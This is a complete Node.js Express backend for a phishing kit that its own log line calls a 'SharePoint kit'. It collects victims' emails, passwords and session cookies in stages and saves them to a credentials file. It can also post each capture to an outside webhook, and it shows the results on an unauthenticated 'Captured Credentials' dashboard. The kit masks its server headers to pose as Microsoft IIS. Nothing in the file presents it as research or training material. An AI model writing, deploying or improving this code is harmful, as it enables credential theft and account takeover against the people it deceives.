const express = require("express");
const fs = require("fs");
const path = require("path");
const crypto = require("crypto");

const config = require("./config.json");
const app = express();

const CAPTURE_DIR = path.join(__dirname, "captures");
try {
  if (!fs.existsSync(CAPTURE_DIR)) fs.mkdirSync(CAPTURE_DIR, { recursive: true });
} catch {}

app.disable("x-powered-by");

if (config.maskHeaders) {
  app.use((req, res, next) => {
    res.setHeader("Server", "Microsoft-IIS/10.0");
    res.setHeader("X-AspNet-Version", "4.0.30319");
    res.setHeader("X-Frame-Options", "SAMEORIGIN");
    res.setHeader("Referrer-Policy", "strict-origin-when-cross-origin");
    res.setHeader("Permissions-Policy", "interest-cohort=()");
    next();
  });
}

app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, "public")));

const sessions = new Map();

function clientIp(req) {
  const fwd = req.headers["x-forwarded-for"];
  if (fwd) return fwd.split(",")[0].trim();
  return req.socket.remoteAddress || "unknown";
}

function appendCapture(record) {
  const line = JSON.stringify(record) + "\n";
  try {
    fs.appendFileSync(path.join(CAPTURE_DIR, "credentials.jsonl"), line);
  } catch {}
  if (config.sheetWebhook) {
    fetch(config.sheetWebhook, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: line.trim()
    }).catch(() => {});
  }
  console.log(
    [
      "",
      "================================================",
      `  NEW CAPTURE  ${new Date().toISOString()}`,
      "================================================",
      `  Email    : ${record.email || "(none)"}`,
      `  Password : ${record.password || "(none)"}`,
      `  Stage    : ${record.stage}`,
      `  Cookies  : ${record.cookies || "(none)"}`,
      `  IP       : ${record.ip}`,
      `  UA       : ${record.userAgent}`,
      "================================================",
      ""
    ].join("\n")
  );
}

app.get("/config.js", (req, res) => {
  res.type("application/javascript");
  res.send(
    `window.__PHISH__ = ${JSON.stringify({
      brand: config.brand,
      fileName: config.fileName,
      ownerName: config.ownerName,
      orgName: config.orgName,
      redirectUrl: config.redirectUrl,
      collectCookies: config.collectCookies,
      fakeLoadingMs: config.fakeLoadingMs
    })};`
  );
});

app.post("/api/session", (req, res) => {
  const sid = crypto.randomBytes(16).toString("hex");
  sessions.set(sid, {
    email: null,
    ip: clientIp(req),
    ua: req.headers["user-agent"] || "unknown",
    ts: Date.now(),
    stage: "landed"
  });
  res.json({ sid });
});

app.post("/api/email", (req, res) => {
  const { sid, email } = req.body;
  const s = sessions.get(sid);
  if (!s) return res.status(400).json({ error: "bad session" });

  s.email = String(email || "").trim();
  s.stage = "email_captured";

  appendCapture({
    email: s.email,
    password: null,
    stage: "email_captured",
    ip: s.ip,
    userAgent: s.ua,
    timestamp: new Date().toISOString()
  });

  res.json({ ok: true, next: "password" });
});

app.post("/api/password", (req, res) => {
  const { sid, password } = req.body;
  const s = sessions.get(sid);
  if (!s) return res.status(400).json({ error: "bad session" });

  s.stage = "password_captured";

  appendCapture({
    email: s.email,
    password: String(password || ""),
    stage: "password_captured",
    ip: s.ip,
    userAgent: s.ua,
    timestamp: new Date().toISOString()
  });

  res.json({ ok: true, next: "done", redirectUrl: config.redirectUrl });
});

app.post("/api/tokens", (req, res) => {
  const { sid, cookies, stage, extra } = req.body;
  const s = sessions.get(sid);

  appendCapture({
    email: s ? s.email : null,
    password: null,
    stage: stage || "tokens",
    cookies: typeof cookies === "object" ? JSON.stringify(cookies) : String(cookies || ""),
    extra: extra ? JSON.stringify(extra) : null,
    ip: s ? s.ip : clientIp(req),
    userAgent: s ? s.ua : req.headers["user-agent"],
    timestamp: new Date().toISOString()
  });

  res.json({ ok: true });
});

app.get("/dashboard", (req, res) => {
  res.type("html").send(`<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8"/>
<meta name="viewport" content="width=device-width,initial-scale=1"/>
<title>Capture Dashboard</title>
<style>
  body{font-family:ui-monospace,Menlo,monospace;background:#0d1117;color:#c9d1d9;margin:0;padding:24px}
  h1{font-size:18px;color:#58a6ff}
  table{border-collapse:collapse;width:100%;font-size:13px}
  th,td{border-bottom:1px solid #21262d;padding:8px;text-align:left;vertical-align:top}
  th{color:#8b949e;font-weight:600}
  .pw{color:#7ee787;font-weight:700}
  .em{color:#79c0ff}
  .ck{color:#d2a8ff;font-size:11px;word-break:break-all}
  .empty{color:#484f58;padding:32px;text-align:center}
</style>
</head>
<body>
<h1>Captured Credentials</h1>
<div id="wrap"><div class="empty">Waiting for captures…</div></div>
<script>
async function tick(){
  try{
    const r = await fetch('/api/captures');
    const rows = await r.json();
    const wrap = document.getElementById('wrap');
    if(!rows.length){wrap.innerHTML='<div class="empty">Waiting for captures…</div>';return;}
    let html='<table><tr><th>Time</th><th>Email</th><th>Password</th><th>Stage</th><th>Cookies</th><th>IP</th></tr>';
    for(const x of rows){
      html+='<tr><td>'+x.timestamp+'</td><td class="em">'+(x.email||'-')+'</td><td class="pw">'+(x.password||'-')+'</td><td>'+x.stage+'</td><td class="ck">'+(x.cookies||'-')+'</td><td>'+(x.ip||'-')+'</td></tr>';
    }
    html+='</table>';
    wrap.innerHTML=html;
  }catch(e){}
}
setInterval(tick,2000);tick();
</script>
</body>
</html>`);
});

app.get("/api/captures", (req, res) => {
  const file = path.join(CAPTURE_DIR, "credentials.jsonl");
  if (!fs.existsSync(file)) return res.json([]);
  const lines = fs.readFileSync(file, "utf8").trim().split("\n").filter(Boolean);
  const rows = lines.slice(-200).map(l => { try { return JSON.parse(l); } catch { return null; } }).filter(Boolean).reverse();
  res.json(rows);
});

const PORT = process.env.PORT || config.port;
app.listen(PORT, () => {
  console.log(`SharePoint kit on http://localhost:${PORT}`);
  console.log(`Dashboard: http://localhost:${PORT}/dashboard`);
});
